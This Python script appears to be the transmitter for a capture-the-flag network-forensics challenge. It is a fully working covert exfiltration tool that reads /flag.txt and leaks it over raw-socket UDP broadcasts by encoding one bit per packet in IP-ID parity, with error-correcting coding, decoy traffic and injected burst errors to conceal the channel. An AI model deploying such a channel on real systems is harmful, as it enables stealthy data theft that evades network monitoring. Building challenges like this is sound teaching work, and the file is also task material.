#!/usr/bin/env python3
"""GHOST transmitter — covert exfiltration over IP-ID parity (raw sockets, no deps).

Runs on the victim. Reads the flag from /flag.txt, turns it into a frame with
ghost_codec (Hamming(7,4) + block interleaver + CCSDS sync marker) and leaks it
one bit per packet: the parity (popcount mod 2) of each carrier packet's 16-bit
IP identification field equals the next frame bit.

To hide the channel and force the solver to actually use the error-correcting
code, the transmitter also emits decoy packets on other UDP ports and injects a
few short burst errors into every frame's payload (never into the clean sync
marker). The block interleaver spreads each burst across many codewords, so one
burst stays within Hamming's one-error-per-codeword budget.

Everything is sent as a directed broadcast so it floods the segment and a
passive sniffer on the bridge sees it — no need to be in the forwarding path.
"""
import os
import sys
import time
import random
import socket
import struct

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import ghost_codec as gc

IFACE            = os.environ.get("GHOST_IFACE", "eth1")
FLAG_PATH        = os.environ.get("GHOST_FLAG_FILE", "/flag.txt")
SRC_IP           = os.environ.get("GHOST_SRC_IP", "192.168.0.2")
DST_IP           = "192.168.0.255"          # directed broadcast: floods the segment
CARRIER_DPORT    = 1337
DECOY_DPORTS     = [137, 5353, 9100, 161]
BIT_INTERVAL     = float(os.environ.get("GHOST_INTERVAL", "0.03"))
DECOY_PROB       = 0.3                       # lighter camouflage -> carrier easier to spot
BURSTS_PER_FRAME = (1, 1)                    # one short burst per frame (still forces FEC use)
BURST_LEN        = (2, 4)                    # length of each burst (<= interleave depth)

ETH_P_ALL = 0x0003


def parity16(x):
    return bin(x).count("1") & 1


def get_mac(iface):
    try:
        with open("/sys/class/net/%s/address" % iface) as f:
            return bytes(int(x, 16) for x in f.read().strip().split(":"))
    except OSError:
        return b"\x02\x00\x00\x00\x00\x02"


def checksum(data):
    if len(data) % 2:
        data += b"\x00"
    s = sum(struct.unpack("!%dH" % (len(data) // 2), data))
    s = (s & 0xffff) + (s >> 16)
    s = (s & 0xffff) + (s >> 16)
    return (~s) & 0xffff


def ip_hdr(src, dst, ident, payload_len, proto=17):
    ver_ihl, tos, total = 0x45, 0, 20 + payload_len
    flags_frag, ttl = 0, 64
    base = struct.pack("!BBHHHBBH4s4s", ver_ihl, tos, total, ident, flags_frag,
                       ttl, proto, 0, socket.inet_aton(src), socket.inet_aton(dst))
    chk = checksum(base)
    return struct.pack("!BBHHHBBH4s4s", ver_ihl, tos, total, ident, flags_frag,
                       ttl, proto, chk, socket.inet_aton(src), socket.inet_aton(dst))


def udp_pkt(sport, dport, data):
    return struct.pack("!HHHH", sport, dport, 8 + len(data), 0) + data


def eth_frame(dst_mac, src_mac, payload):
    return dst_mac + src_mac + struct.pack("!H", 0x0800) + payload


def ipid_for_bit(bit):
    r = random.getrandbits(16)
    if parity16(r) != bit:
        r ^= 1
    return r


def one_packet(src_mac, src_ip, dst_ip, ident, dport, data):
    payload = ip_hdr(src_ip, dst_ip, ident, 8 + len(data)) + \
        udp_pkt(random.randint(1024, 65535), dport, data)
    return eth_frame(b"\xff" * 6, src_mac, payload)


def main():
    with open(FLAG_PATH, "rb") as f:
        flag = f.read().strip()

    frame = gc.frame_bits(flag)                 # preamble(32) + coded payload
    pre_len = gc.PREAMBLE_LEN

    s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(ETH_P_ALL))
    s.bind((IFACE, 0))
    src_mac = get_mac(IFACE)

    while True:
        # burst-error positions, payload only — the sync marker stays clean
        noise = set()
        for _ in range(random.randint(*BURSTS_PER_FRAME)):
            start = random.randrange(pre_len, len(frame) - BURST_LEN[1])
            for i in range(start, start + random.randint(*BURST_LEN)):
                noise.add(i)

        for idx, bit in enumerate(frame):
            tx = bit ^ (1 if idx in noise else 0)
            s.send(one_packet(src_mac, SRC_IP, DST_IP, ipid_for_bit(tx),
                              CARRIER_DPORT, b"GHOSTBEACON"))
            if random.random() < DECOY_PROB:
                decoy = bytes(random.randint(4, 20))
                s.send(one_packet(src_mac, SRC_IP, DST_IP, random.getrandbits(16),
                                  random.choice(DECOY_DPORTS), decoy))
            time.sleep(BIT_INTERVAL)


if __name__ == "__main__":
    main()
